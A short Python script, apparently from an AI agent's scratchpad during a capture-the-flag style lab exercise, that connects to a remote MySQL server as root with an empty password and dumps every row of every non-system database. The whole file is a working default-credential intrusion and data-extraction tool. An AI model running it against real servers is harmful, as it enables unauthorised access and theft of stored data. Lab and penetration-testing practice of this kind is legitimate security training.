import pymysql, sys, json

HOST = "10.129.95.232"
OUT = "/mnt/c/Users/uznbc/AppData/Local/Temp/claude/s/840590893003/scratchpad/sequel"

def run(cur, q):
    cur.execute(q)
    return cur.fetchall()

try:
    conn = pymysql.connect(host=HOST, user="root", password="", port=3306, connect_timeout=15)
except Exception as e:
    print("CONNECT FAILED:", e); sys.exit(1)

print("[+] Connected to MySQL as root (no password)")
with conn.cursor() as cur:
    ver = run(cur, "SELECT VERSION();")
    print("VERSION:", ver[0][0])
    dbs = run(cur, "SHOW DATABASES;")
    print("DATABASES:", [d[0] for d in dbs])
    # focus on non-system db (htb)
    for (db,) in dbs:
        if db in ("information_schema", "performance_schema", "mysql", "sys"):
            continue
        print(f"\n=== DB: {db} ===")
        cur.execute(f"USE `{db}`;")
        tabs = run(cur, "SHOW TABLES;")
        for (t,) in tabs:
            print(f"-- TABLE {db}.{t} --")
            try:
                rows = run(cur, f"SELECT * FROM `{t}`;")
                for r in rows:
                    print("   ", r)
            except Exception as e:
                print("   ERR", e)
conn.close()
